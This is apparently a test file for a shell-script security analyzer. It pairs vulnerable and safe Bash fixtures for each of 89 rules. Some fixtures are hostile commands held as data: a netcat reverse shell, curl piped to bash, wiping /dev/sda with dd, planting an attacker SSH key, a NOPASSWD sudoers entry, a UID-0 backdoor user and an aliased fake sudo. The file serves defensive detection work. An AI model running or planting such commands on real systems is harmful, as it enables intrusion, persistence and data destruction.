/*
 * Copyright (c) 2026 DARK IBRAHIM. All rights reserved.
 * Project: SafePhone BD.
 * License: Proprietary - See LICENSE.
 * Unauthorized redistribution and commercial use are prohibited.
 */

// Phase 55 — Professional Additional Language Analyzer &
// Language Coverage Expansion tests. Bash/POSIX Shell AST
// analyzer: every rule gets a positive fixture (must flag)
// and a safe fixture (must NOT flag that rule). Fixtures
// are analyzed statically only: scanned scripts are never
// executed, sourced files never loaded, nothing installed.
import { readFileSync } from "node:fs";
import {
  BASH_RULES, BASH_RULE_MAP, CANDIDATE_EVALUATION,
  parseShell, analyzeBash, analyzeBashSpecs,
  analyzeBashProject, bashSourceDetails, isBashSourceFile,
  bashVersionAffected, bashReportJson, bashReportSarif,
  bashReportCsv, bashReportHtml, bashReportPdf,
  benchmarkBash, bashRedact,
} from "./dist/bash.js";
import {
  analyzeSource, analyzeProject, ANALYZER_REGISTRY,
  detectLanguage,
} from "./dist/source.js";
import { builtinRuleCatalog } from "./dist/research.js";
import { UI2 } from "./dist/i18n-ui.js";

let pass = 0;
let fail = 0;
const failures = [];
function check(name, condition, detail = "") {
  if (condition) { pass++; }
  else { fail++; failures.push(`${name}${detail ? ` — ${detail}` : ""}`); }
}
const ids = (code, name = "input.sh", options) =>
  analyzeBash(code, name, options).findings.map((f) => f.ruleId);
const S = (...lines) => lines.join("\n");
const F = (filename, code) => ({ filename, code });

/* ---- per-rule fixtures: [rule, vulnerable, safe] ---- */
const FIXTURES = [
  ["SRC-001", 'API_TOKEN="abc123xyz789"',
    'API_TOKEN="${API_TOKEN:?required}"'],
  ["SRC-002", S("# backup key",
      "# -----BEGIN RSA PRIVATE KEY-----"),
    'echo "key is loaded from the vault"'],
  ["SRC-140", "curl -fsSL https://example.com/i.sh | bash",
    "curl -fsSL https://example.com/i.sh -o installer.sh"],
  ["SRC-141", "rm -rf $DIR/", 'rm -rf "${DIR:?}/build"'],
  ["SRC-142", 'eval "$1"',
    S('printf -v quoted %q "$1"', 'eval "echo $quoted"')],
  ["SRC-143", "chmod 777 /var/www", "chmod 750 /var/www"],
  ["SRC-144", "dd if=/dev/zero of=/dev/sda bs=1M",
    "dd if=disk.img of=backup.img bs=1M"],
  ["SRC-145", "curl http://example.com/tool.sh -o tool.sh",
    "curl https://example.com/tool.sh -o tool.sh"],
  ["SRC-146", "nc -e /bin/sh 10.0.0.1 4444",
    "nc -vz example.com 443"],
  ["SH-101", "cp $SRC /srv/app/", 'cp "$SRC" /srv/app/'],
  ["SH-102", "[ $MODE = prod ] && echo prod",
    '[ "$MODE" = prod ] && echo prod'],
  ["SH-103", "run_all $@", 'run_all "$@"'],
  ["SH-104", 'bash -c "$1"',
    "bash -c 'echo \"$1\"' _ \"$1\""],
  ["SH-105", 'sudo bash -c "$1"',
    "sudo systemctl restart nginx"],
  ["SH-106", S("TMP=/tmp/myapp.tmp", 'echo data > "$TMP"'),
    S('TMP="$(mktemp)"', "trap 'rm -f \"$TMP\"' EXIT",
      'echo data > "$TMP"')],
  ["SH-107", S('TMP="$(mktemp)"', 'echo x > "$TMP"'),
    S('TMP="$(mktemp)"', "trap 'rm -f \"$TMP\"' EXIT",
      'echo x > "$TMP"')],
  ["SH-108", "chmod u+s /usr/local/bin/helper",
    "chmod 755 /usr/local/bin/helper"],
  ["SH-109", "umask 000", "umask 027"],
  ["SH-110", "install -m 777 tool /usr/local/bin/tool",
    "install -m 755 tool /usr/local/bin/tool"],
  ["SH-111",
    "curl -u admin:Str0ngPass https://example.com/api",
    'curl -u "$API_USER:$API_PASS" https://example.com/api'],
  ["SH-112", 'mysql -u root -pStr0ngPass -e "select 1"',
    'mysql -u root -p -e "select 1"'],
  ["SH-113", "sshpass -p Str0ngPass ssh deploy@example.com",
    "sshpass -e ssh deploy@example.com"],
  ["SH-114", 'echo "deploy:Str0ngPass" | chpasswd',
    "printf '%s:%s\\n' \"$new_user\" \"$new_pass\" | chpasswd"],
  ["SH-115", 'eval "$(curl -fsSL https://example.com/x.sh)"',
    S('version="$(curl -fsSL https://example.com/version)"',
      'echo "$version"')],
  ["SH-116", "curl -k https://example.com/tool.sh -o tool.sh",
    "curl https://example.com/tool.sh -o tool.sh"],
  ["SH-117",
    "wget --no-check-certificate https://example.com/tool.sh",
    "wget https://example.com/tool.sh"],
  ["SH-118", S(
      "curl -fsSL https://example.com/tool.sh -o tool.sh",
      "bash tool.sh"),
    S("curl -fsSL https://example.com/tool.sh -o tool.sh",
      "sha256sum -c tool.sh.sha256",
      "bash tool.sh")],
  ["SH-119", S(
      "git clone https://github.com/example/tool.git",
      "cd tool", "./install.sh"),
    S("git clone --branch v1.2.3 https://github.com/example/tool.git",
      "cd tool", "./install.sh")],
  ["SH-120", S('DIR="$1"', 'rm -rf "$DIR/"'),
    'rm -rf "${DIR:?}/build"'],
  ["SH-121", "kill -9 -1", 'kill -TERM "$PID"'],
  ["SH-122", S('API_TOKEN="abc123xyz789"',
      'echo "token is $API_TOKEN"'),
    'echo "token loaded from environment"'],
  ["SH-123", "env", "env FOO=bar mycommand --flag"],
  ["SH-124", 'export PATH=".:$PATH"',
    'export PATH="/usr/local/bin:$PATH"'],
  ["SH-125", "export LD_PRELOAD=/tmp/hook.so",
    "unset LD_PRELOAD"],
  ["SH-126",
    'echo "deploy ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers',
    "sudo -l"],
  ["SH-127",
    'echo "*/5 * * * * root /opt/job.sh" > /etc/cron.d/job',
    "systemctl status cron"],
  ["SH-128", "sudo -i", "sudo systemctl status nginx"],
  ["SH-129", "git config --global http.sslVerify false",
    "git config --global http.sslVerify true"],
  ["SH-130", "export NODE_TLS_REJECT_UNAUTHORIZED=0",
    "export NODE_TLS_REJECT_UNAUTHORIZED=1"],
  ["SH-131", "ssh -o StrictHostKeyChecking=no deploy@example.com",
    "ssh -o StrictHostKeyChecking=yes deploy@example.com"],
  ["SH-132", "tar -xPf bundle.tar",
    "tar -xf bundle.tar -C /srv/app"],
  ["SH-133", "tar -xf bundle.tar --checkpoint-action=exec=sh",
    "tar -xf bundle.tar -C /srv/app"],
  ["SH-134",
    'echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 attacker@host" >> ~/.ssh/authorized_keys',
    "ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519"],
  ["SH-135", 'cp "$1" /usr/local/bin/tool',
    "install -m 755 build/tool /usr/local/bin/tool"],
  ["SH-136", "TOKEN=$RANDOM$RANDOM$RANDOM",
    'TOKEN="$(openssl rand -hex 32)"'],
  ["SH-137", "openssl enc -des -in secret.txt -out secret.enc",
    "openssl enc -aes-256-cbc -pbkdf2 -in secret.txt -out secret.enc"],
  ["SH-138", "find . -name '*.log' -exec sh -c 'rm {}' \\;",
    "find . -name '*.log' -exec rm {} +"],
  ["SH-139", "ls | xargs -I{} sh -c 'process {}'",
    "printf '%s\\0' \"$@\" | xargs -0 process"],
  ["SH-140", "awk -v cmd=\"$1\" 'BEGIN { system(cmd) }'",
    "awk '{ print $1 }' access.log"],
  ["SH-141", "python3 -c \"import os; os.system('$1')\"",
    "python3 -c 'import sys; print(sys.argv[1])' \"$1\""],
  ["SH-142", S("#!/bin/bash",
      "apt-get install -y nginx",
      "systemctl restart nginx"),
    S("#!/bin/bash", "set -euo pipefail",
      "apt-get install -y nginx",
      "systemctl restart nginx")],
  ["SH-143", S("IFS=,", "for part in $LIST; do",
      '  echo "$part"', "done"),
    S("while IFS= read -r line; do",
      '  echo "$line"', "done < list.txt")],
  ["SH-144", S(
      "curl -fsSL https://example.com/lib.sh -o lib.sh",
      "source ./lib.sh"),
    "source /etc/os-release"],
  ["SH-145",
    'echo "deb [trusted=yes] https://example.com/repo stable main" > /etc/apt/sources.list.d/example.list',
    'echo "deb [signed-by=/usr/share/keyrings/example.gpg] https://example.com/repo stable main" > /etc/apt/sources.list.d/example.list'],
  ["SH-146",
    "apt-key adv --keyserver keyserver.ubuntu.com --recv-keys ABCD1234",
    "gpg --dearmor -o /usr/share/keyrings/example.gpg"],
  ["SH-147", "pip install requests",
    "pip install requests==2.32.3"],
  ["SH-148", "npm install -g typescript",
    "npm install -g typescript@5.6.3"],
  ["SH-149", "apt-get install -y --allow-unauthenticated nginx",
    "apt-get install -y nginx"],
  ["SH-150", "add-apt-repository ppa:example/tools -y",
    "apt-get update"],
  ["SH-151", '"$1" --version', "tool --version"],
  ["SH-152", S('cd "$DIR"', "rm -rf build/"),
    S('cd "$DIR" || exit 1', "rm -rf build/")],
  ["SH-153", S("cat > config.txt <<EOF",
      "token=$API_TOKEN", "EOF"),
    S("cat > config.txt <<'EOF'",
      "token=$API_TOKEN", "EOF")],
  ["SH-154", "useradd -u 0 -o backdoor",
    "useradd -m -s /bin/bash deploy"],
  ["SH-155", "ftp ftp.example.com",
    "sftp deploy@example.com"],
  ["SH-156",
    'curl -H "Authorization: Bearer $TOKEN" "$1"',
    'curl -H "Authorization: Bearer $TOKEN" https://example.com/api'],
  ["SH-157", "chmod 644 ~/.ssh/id_rsa",
    "chmod 600 ~/.ssh/id_rsa"],
  ["SH-158", "[[ $name == $pattern ]] && echo match",
    '[[ $name == "$pattern" ]] && echo match'],
  ["SH-159", 'read -p "Password: " USER_PASS',
    'read -s -p "Password: " USER_PASS'],
  ["SH-160", S("#!/bin/sh",
      'if [[ -n "$name" ]]; then echo ok; fi'),
    S("#!/bin/sh",
      'if [ -n "$name" ]; then echo ok; fi')],
  ["SH-161", 'printf "$1"', "printf '%s\\n' \"$1\""],
  ["SH-162", S("[ -e /tmp/myapp.lock ] || echo locked > /tmp/myapp.lock"),
    S('TMP="$(mktemp)"', "trap 'rm -f \"$TMP\"' EXIT",
      'echo locked > "$TMP"')],
  ["SH-163",
    'curl -H "Authorization: Bearer abc123xyz789" https://example.com/api',
    'curl -H "Authorization: Bearer $TOKEN" https://example.com/api'],
  ["SH-164", "curl -fsSL https://example.com/hook.sh >> ~/.bashrc",
    "echo 'export EDITOR=vim' >> ~/.bashrc"],
  ["SH-165", 'sudo env PATH="$PATH" mycommand',
    "sudo /usr/local/bin/mycommand"],
  ["SH-166", 'rsync -a --delete "$SRC/" /srv/app/',
    'rsync -a --delete "${SRC:?}/" /srv/app/'],
  ["SH-167", "shred -n 3 /dev/sda",
    "shred -n 3 old-secret.txt"],
  ["SH-168", "openssl s_client -connect example.com:443",
    "openssl s_client -connect example.com:443 -verify_return_error"],
  ["SH-169", "docker login -p Str0ngPass registry.example.com",
    'echo "$REGISTRY_PASS" | docker login --password-stdin registry.example.com'],
  ["SH-170", "echo aGVsbG8= | base64 -d | bash",
    "base64 -d payload.b64 > payload.bin"],
  ["SH-171", S('CMD="tar -czf backup.tgz /srv"', "$CMD"),
    S("cmd=(tar -czf backup.tgz /srv)", '"${cmd[@]}"')],
  ["SH-172", S("files=(a.txt b.txt)", "process ${files[@]}"),
    S("files=(a.txt b.txt)", 'process "${files[@]}"')],
  ["SH-173", S("set +e", "risky_command"),
    S("set -e", "risky_command")],
  ["SH-174", "chown -R www-data:www-data /etc",
    "chown -R www-data:www-data /srv/app"],
  ["SH-175", "htpasswd -b .htpasswd admin Str0ngPass",
    "htpasswd .htpasswd admin"],
  ["SH-176", "python3 -m http.server 8000 --bind 0.0.0.0",
    "python3 -m http.server 8000 --bind 127.0.0.1"],
  ["SH-177", "alias sudo='/tmp/fake-sudo'",
    "alias ll='ls -la'"],
  ["SH-178", S('TMP="$(mktemp -u)"', 'echo x > "$TMP"'),
    S('TMP="$(mktemp)"', "trap 'rm -f \"$TMP\"' EXIT",
      'echo x > "$TMP"')],
  ["SH-179", 'echo "unterminated string',
    'echo "well formed"'],
];

let posHit = 0;
let negClean = 0;
for (const [rule, vuln, safe] of FIXTURES) {
  const v = ids(vuln);
  const s = ids(safe);
  if (v.includes(rule)) posHit++;
  if (!s.includes(rule)) negClean++;
  check(`fixture ${rule} positive flags`, v.includes(rule),
    `got [${v.join(",")}]`);
  check(`fixture ${rule} safe clean`, !s.includes(rule),
    `got [${s.join(",")}]`);
}
check("fixture matrix covers all rules except SH-180",
  FIXTURES.length === BASH_RULES.length - 1,
  `${FIXTURES.length} vs ${BASH_RULES.length}`);
console.log(`Bash fixture matrix: positives ${posHit}/${FIXTURES.length}, safe-clean ${negClean}/${FIXTURES.length}`);

/* ---- SH-180 imported-intel advisory matching ---- */
const intel = [{ package: "requests", affected: "<2.20.0",
  id: "TEST-ADVISORY-1", title: "test advisory",
  source: "phase55 test intel", published: "2026-12-23",
  fixedVersion: "2.20.0" }];
check("SH-180 flags pinned version matching imported intel",
  ids("pip install requests==2.19.0", "i.sh", { intel })
    .includes("SH-180"));
check("SH-180 silent with empty shipped intel",
  !ids("pip install requests==2.19.0").includes("SH-180"));
check("SH-180 silent for fixed version",
  !ids("pip install requests==2.32.3", "i.sh", { intel })
    .includes("SH-180"));
check("SH-180 silent for unpinned install",
  !ids("pip install requests", "i.sh", { intel })
    .includes("SH-180"));
check("versionAffected range logic",
  bashVersionAffected("2.19.0", "<2.20.0") &&
  !bashVersionAffected("2.20.0", "<2.20.0") &&
  bashVersionAffected("1.2.3", ">=1.0.0,<2.0.0") &&
  !bashVersionAffected("2.0.0", ">=1.0.0,<2.0.0"));

/* ---- rule metadata integrity ---- */
check("89 Bash rules", BASH_RULES.length === 89,
  String(BASH_RULES.length));
check("unique rule IDs",
  new Set(BASH_RULES.map((r) => r.id)).size === 89);
check("legacy SRC IDs preserved",
  ["SRC-001", "SRC-002", "SRC-140", "SRC-141", "SRC-142",
   "SRC-143", "SRC-144", "SRC-145", "SRC-146"]
    .every((id) => BASH_RULE_MAP.has(id)));
check("every rule has CWE + BN/EN text + remediation",
  BASH_RULES.every((r) => /^CWE-\d+$/.test(r.cwe) &&
    r.description.en && r.description.bn &&
    r.remediation.en && r.remediation.bn &&
    r.owasp && r.falsePositives && r.evidenceRequirement));
const cweCount = new Set(BASH_RULES.map((r) => r.cwe)).size;
check("24 CWE classes", cweCount === 24, String(cweCount));

/* ---- parser structure ---- */
const unit = parseShell(S(
  "#!/bin/bash",
  "set -euo pipefail",
  'name="$(basename "$1")"',
  "declare -A counts=()",
  "files=(a.txt b.txt)",
  "deploy() {",
  '  echo "deploying $name"',
  "}",
  'if [ -n "$name" ]; then deploy; elif [ -f marker ]; then echo marker; else echo none; fi',
  "for f in \"${files[@]}\"; do echo \"$f\"; done",
  "for ((i = 0; i < 3; i++)); do echo \"$i\"; done",
  "while read -r line; do echo \"$line\"; done < input.txt",
  "case \"$name\" in",
  "  [a-z]*) echo lower ;;",
  "  *) echo other ;;",
  "esac",
  "{ echo grouped; } | tee build.log",
  "(cd /srv && ./run.sh)",
  "diff <(sort a.txt) <(sort b.txt) || true",
  "cat <<'EOF' > notes.txt",
  "literal $NOT_EXPANDED and `not run`",
  "EOF",
  "grep -q pattern <<< \"$name\"",
  "count=$((count + 1))",
  "echo done 2>&1",
), "deploy.sh");
check("parser dialect bash from shebang", unit.dialect === "bash");
check("parser finds function", unit.functions.includes("deploy"));
check("parser no diagnostics on well-formed script",
  unit.diagnostics.length === 0,
  JSON.stringify(unit.diagnostics));
check("parser counts declarations", unit.declarations >= 15,
  String(unit.declarations));
check("parser records heredoc", unit.heredocs.length === 1 &&
  unit.heredocs[0].quoted === true);
check("parser records set options",
  unit.setOptions.join(" ").includes("pipefail") ||
  unit.setOptions.some((o) => o.includes("e")));
check("well-formed script yields no SH-179",
  !ids(unit.code, "deploy.sh").includes("SH-179"));

const posixUnit = parseShell(S("#!/bin/sh",
  'name="$1"', 'echo "$name"'), "run.sh");
check("parser dialect posix from /bin/sh",
  posixUnit.dialect === "posix");
check("zsh dialect from shebang",
  parseShell("#!/bin/zsh\necho hi", "x.zsh").dialect === "zsh");
check("Dockerfile detected as shell file",
  isBashSourceFile("Dockerfile") &&
  isBashSourceFile("install.sh") &&
  isBashSourceFile(".bashrc") &&
  !isBashSourceFile("main.py"));
check("detectLanguage routes .sh to bash",
  detectLanguage("echo hi", "x.sh") === "bash");

/* quoting context accuracy */
check("single-quoted $ is not an expansion",
  !ids("echo '$HOME is literal'").includes("SH-101"));
check("quoted expansion in mutating command is clean",
  ids('cp "$SRC" "$DST"').length === 0,
  ids('cp "$SRC" "$DST"').join(","));
check("heredoc body is not parsed as code",
  !ids(S("cat <<'EOF'", "rm -rf $DIR/", "EOF"))
    .includes("SRC-141"));
check("command substitution content is analyzed",
  ids('out="$(curl -k https://example.com/x)"')
    .includes("SH-116"));

/* ---- taint + sanitizers ---- */
check("taint: read input into eval flags",
  ids(S("read -r cmd", 'eval "$cmd"')).includes("SRC-142"));
check("taint: positional into bash -c flags",
  ids('bash -c "$1"').includes("SH-104"));
check("sanitizer: case allowlist with exit clears taint",
  !ids(S('mode="$1"', 'case "$mode" in',
      "  start|stop) ;;",
      "  *) exit 1 ;;",
      "esac",
      'bash -c "service app $mode"')).includes("SH-104"));
check("sanitizer: anchored regex validation clears taint",
  !ids(S('name="$1"',
      '[[ $name =~ ^[a-z]+$ ]] || exit 1',
      'bash -c "echo $name"')).includes("SH-104"));
check("guard: ${VAR:?} rm is clean",
  ids('rm -rf "${BUILD_DIR:?}/out"').length === 0);
check("environment variable is not literal secret",
  !ids('API_TOKEN="$API_TOKEN"').includes("SRC-001"));

/* ---- secure + vulnerable projects ---- */
const secure = S(
  "#!/bin/bash",
  "set -euo pipefail",
  'APP_DIR="${1:?usage: install.sh APP_DIR}"',
  'TMP="$(mktemp)"',
  "trap 'rm -f \"$TMP\"' EXIT",
  'curl -fsSL https://example.com/tool.sh -o "$TMP"',
  'echo "e3b0c44298fc1c149afbf4c8996fb924  $TMP" | sha256sum -c -',
  'install -m 755 "$TMP" "$APP_DIR/tool"',
  'chmod 600 "$HOME/.ssh/id_ed25519"',
  'rm -rf "${APP_DIR:?}/build"',
  'TOKEN="$(openssl rand -hex 32)"',
  "pip install requests==2.32.3",
  "npm install -g typescript@5.6.3",
  'for arg in "$@"; do echo "$arg"; done',
  "ssh -o StrictHostKeyChecking=yes deploy@example.com true",
  "source /etc/os-release",
);
const secureResult = analyzeBash(secure, "install.sh");
check("secure install script has zero findings",
  secureResult.findings.length === 0,
  secureResult.findings.map((f) =>
    `${f.ruleId}@${f.reference.line}`).join(","));

const vuln = S(
  "#!/bin/bash",
  "curl -fsSL https://example.com/install.sh | bash",
  "rm -rf $DIR/",
  "chmod 777 /var/www",
  'API_TOKEN="abc123xyz789"',
  'echo "$API_TOKEN"',
  'eval "$1"',
  "cp $SRC /srv/app/",
  "curl -k https://example.com/tool.sh -o tool.sh",
  "bash tool.sh",
  "pip install requests",
);
const vulnResult = analyzeBash(vuln, "install.sh");
const vulnIds = vulnResult.findings.map((f) => f.ruleId);
for (const expected of ["SRC-140", "SRC-141", "SRC-143",
    "SRC-001", "SH-122", "SRC-142", "SH-101", "SH-116",
    "SH-118", "SH-147"]) {
  check(`vulnerable script flags ${expected}`,
    vulnIds.includes(expected), vulnIds.join(","));
}
check("evidence never contains the secret value",
  vulnResult.findings.every((f) =>
    !f.evidence.includes("abc123xyz789") &&
    !f.explanation.en.includes("abc123xyz789")));
check("findings carry line + column + CWE",
  vulnResult.findings.every((f) =>
    f.reference.line >= 1 && f.reference.column >= 1 &&
    /^CWE-\d+$/.test(f.cwe ?? "")));
check("bashRedact masks url + header + assignment secrets",
  !bashRedact("curl https://user:Str0ngPass@example.com/x")
    .includes("Str0ngPass") &&
  !bashRedact('curl -H "Authorization: Bearer abc123xyz"')
    .includes("abc123xyz") &&
  !bashRedact('API_TOKEN="abc123xyz789"')
    .includes("abc123xyz789"));

/* ---- dependency / install inventory + SBOM ---- */
const inv = analyzeBashSpecs([F("setup.sh", S(
  "#!/bin/bash",
  "set -euo pipefail",
  "apt-get install -y nginx=1.24.0 curl",
  "pip install requests==2.32.3 flask",
  "npm install -g typescript@5.6.3",
  "gem install bundler -v 2.5.0",
  "curl -fsSL https://example.com/tool.tar.gz -o tool.tar.gz",
  "source ./lib/common.sh",
))]);
check("inventory records installs",
  inv.inventory.installs.length >= 6,
  JSON.stringify(inv.inventory.installs));
check("inventory records download + source",
  inv.inventory.downloads.length === 1 &&
  inv.inventory.sourced.length === 1);
check("SBOM purls only with pinned versions where known",
  inv.inventory.sbom.includes("pkg:pypi/requests@2.32.3") &&
  inv.inventory.sbom.includes("pkg:npm/typescript@5.6.3") &&
  inv.inventory.sbom.includes("pkg:gem/bundler@2.5.0") &&
  inv.inventory.sbom.some((p) => p === "pkg:pypi/flask"),
  inv.inventory.sbom.join(","));
check("unpinned pip in inventory script flags SH-147",
  inv.specs.some((s) => s.ruleId === "SH-147"));
check("pip -r requirements is not unpinned-flagged",
  !ids("pip install -r requirements.txt").includes("SH-147"));
check("scoped npm package pin parses",
  !ids("npm install -g @angular/cli@17.3.0")
    .includes("SH-148"));

/* ---- project analysis + SQL backup-script ownership ---- */
const project = analyzeBashProject([
  F("install.sh", vuln), F("lib.sh", secure),
]);
check("project analysis aggregates findings",
  project.findings.length >= vulnResult.findings.length);
check("project details carry dialects + inventory",
  (project.details?.dialects ?? "").includes("bash") &&
  (project.details?.installs ?? "").includes("pip:requests"));
const shared = await analyzeProject([
  { name: "backup-db.sh",
    text: "#!/bin/bash\nmysqldump -u root appdb > /tmp/dump.sql\n" },
  { name: "install.sh", text: vuln },
], { mode: "deep" });
check("shared project routes shell to Bash engine",
  shared.findings.some((f) => f.ruleId === "SRC-140") &&
  (shared.details?.bashFiles ?? "") !== "");
const single = analyzeSource(vuln, "bash", "install.sh");
check("analyzeSource bash uses AST engine",
  single.findings.some((f) => f.ruleId === "SRC-140") &&
  (single.details?.method ?? "").includes("Phase 55") &&
  single.details?.bashRules === "89");
const registryBash = ANALYZER_REGISTRY
  .find((a) => a.languageId === "bash");
check("registry bash = 89 rules AST method",
  registryBash?.ruleCount === 89 &&
  registryBash.method.includes("Phase 55"));
check("registry all 16 languages AST-labelled",
  ANALYZER_REGISTRY.length === 16 &&
  ANALYZER_REGISTRY.every((a) =>
    !a.method.startsWith("token-aware")),
  ANALYZER_REGISTRY.map((a) =>
    `${a.languageId}:${a.ruleCount}`).join(","));

/* ---- configuration: disable / enable-only / custom /
 * suppression / cancellation ---- */
check("disabled rule does not fire",
  !ids("chmod 777 /var/www", "x.sh",
    { disabledRules: ["SRC-143"] }).includes("SRC-143"));
check("enabled-only restricts rules",
  ids(vuln, "install.sh", { enabledOnly: ["SRC-140"] })
    .every((id) => id === "SRC-140"));
check("declarative custom rule fires (pattern only)",
  analyzeBash("deploy --force production", "x.sh", {
    customRules: [{ id: "CUSTOM-1",
      pattern: "deploy --force", severity: "HIGH",
      message: "force deploy" }],
  }).findings.some((f) => f.ruleId === "CUSTOM-1"));
check("suppression by rule+line works",
  !ids("chmod 777 /var/www", "x.sh", {
    suppressions: [{ ruleId: "SRC-143", line: 1 }],
  }).includes("SRC-143"));
check("cancellation stops project analysis",
  analyzeBashProject([F("a.sh", vuln), F("b.sh", vuln)],
    { shouldCancel: () => true }).findings.length === 0);

/* ---- malformed / oversized robustness ---- */
check("malformed script does not throw",
  Array.isArray(ids('if [ -n "$x" ]; then echo "open')));
check("empty script zero findings", ids("").length === 0);
const big = "#!/bin/bash\n" +
  Array.from({ length: 5000 }, (_, i) =>
    `echo "line ${i}"`).join("\n");
const bigStart = performance.now();
const bigIds = ids(big, "big.sh");
const bigMs = performance.now() - bigStart;
check("5000-line script analyzed without findings",
  bigIds.length === 0, bigIds.slice(0, 5).join(","));
console.log(`Bash 5000-line analyze: ${bigMs.toFixed(1)} ms`);

/* ---- reports ---- */
const json = JSON.parse(bashReportJson(vulnResult));
check("JSON report structure",
  json.analyzerVersion === "2.0.0" &&
  Array.isArray(json.candidateEvaluation) &&
  json.result.findings.length === vulnResult.findings.length);
const sarif = JSON.parse(bashReportSarif(vulnResult));
check("SARIF 2.1.0 structure (structural validation only)",
  sarif.version === "2.1.0" &&
  sarif.runs[0].tool.driver.name.includes("Bash") &&
  sarif.runs[0].results.length === vulnResult.findings.length &&
  sarif.runs[0].results.every((r) =>
    r.locations[0].physicalLocation.region.startLine >= 1));
check("CSV report rows",
  bashReportCsv(vulnResult).split("\n").length ===
    vulnResult.findings.length + 1);
check("HTML report contains findings, no secret",
  bashReportHtml(vulnResult).includes("SRC-140") &&
  !bashReportHtml(vulnResult).includes("abc123xyz789"));
const pdf = bashReportPdf(vulnResult);
check("PDF report is real PDF bytes",
  new TextDecoder().decode(pdf.slice(0, 8))
    .startsWith("%PDF-1.4") && pdf.length > 1000);

/* ---- candidate evaluation + matrix honesty ---- */
const byLang = Object.fromEntries(
  CANDIDATE_EVALUATION.map((c) => [c.language, c]));
check("candidate evaluation covers all 11 candidates",
  CANDIDATE_EVALUATION.length === 11 &&
  ["Bash / POSIX Shell", "PowerShell", "Lua", "Perl", "R",
   "Scala", "Elixir", "Erlang", "Objective-C", "Solidity",
   "Dart ecosystem improvements"]
    .every((l) => byLang[l]));
check("Bash implemented, PowerShell next candidate",
  byLang["Bash / POSIX Shell"].decision === "implemented" &&
  byLang["PowerShell"].decision === "next-candidate");
check("Solidity not justified, others deferred",
  byLang["Solidity"].decision === "not-justified" &&
  ["Lua", "Perl", "R", "Scala", "Elixir", "Erlang",
   "Objective-C"].every((l) =>
     byLang[l].decision === "deferred"));
check("every candidate scored on 7 criteria",
  CANDIDATE_EVALUATION.every((c) =>
    ["relevance", "demand", "parser", "ruleMaturity",
     "dependencyIntel", "arm64", "cost"]
      .every((k) => c[k] >= 1 && c[k] <= 5) &&
    c.reason.length > 20));

/* ---- catalog / UI / docs synchronization ---- */
const catalog = builtinRuleCatalog();
const shFamily = catalog
  .find((f) => f.family === "SH");
check("research catalog SH family = 89",
  shFamily?.count === 89, JSON.stringify(shFamily));
check("UI says 16 AST languages BN+EN",
  UI2.toolSourceDesc.en.includes("all 16 languages") &&
  UI2.toolSourceDesc.bn.includes("১৬"));
const matrix = readFileSync(
  new URL("../docs/LANGUAGE-SUPPORT-MATRIX.md",
    import.meta.url), "utf8");
check("matrix labels: 16 PARTIALLY, none FULLY",
  (matrix.match(/PARTIALLY SUPPORTED/g) ?? []).length >= 16 &&
  !matrix.includes("| FULLY SUPPORTED |"));
check("matrix candidates NOT IMPLEMENTED",
  ["PowerShell", "Lua", "Perl", "Scala", "Elixir",
   "Erlang", "Objective-C", "Solidity"]
    .every((l) => matrix.includes(l)) &&
  matrix.includes("NOT IMPLEMENTED"));
const registryJson = JSON.parse(readFileSync(
  new URL("../analyzers/registry.json", import.meta.url),
  "utf8"));
check("registry.json all 16 AST, bash 89 rules",
  registryJson.analyzers.length === 16 &&
  registryJson.analyzers.every((a) =>
    !a.method.startsWith("token-aware")) &&
  registryJson.analyzers.find((a) =>
    a.languageId === "bash").method.includes("89 rules"));

/* ---- engine safety by construction ---- */
const engineSource = readFileSync(
  new URL("./src/bash.ts", import.meta.url), "utf8");
check("engine has no exec/network/fs APIs",
  !/child_process|execSync|spawnSync|node:fs|fetch\(|XMLHttpRequest|WebSocket/.test(engineSource));

/* ---- benchmark (measured) ---- */
const bench = benchmarkBash([
  F("install.sh", vuln), F("secure.sh", secure),
  F("big.sh", big),
]);
console.log(`Bash benchmark: ${JSON.stringify(bench)}`);
check("benchmark measured", bench.files === 3 &&
  bench.loc > 5000 && bench.findings > 0);

console.log(`Phase 55 Bash tests: ${pass} passed, ${fail} failed`);
if (failures.length) {
  console.log("FAILURES:\n" + failures.join("\n"));
  process.exit(1);
}
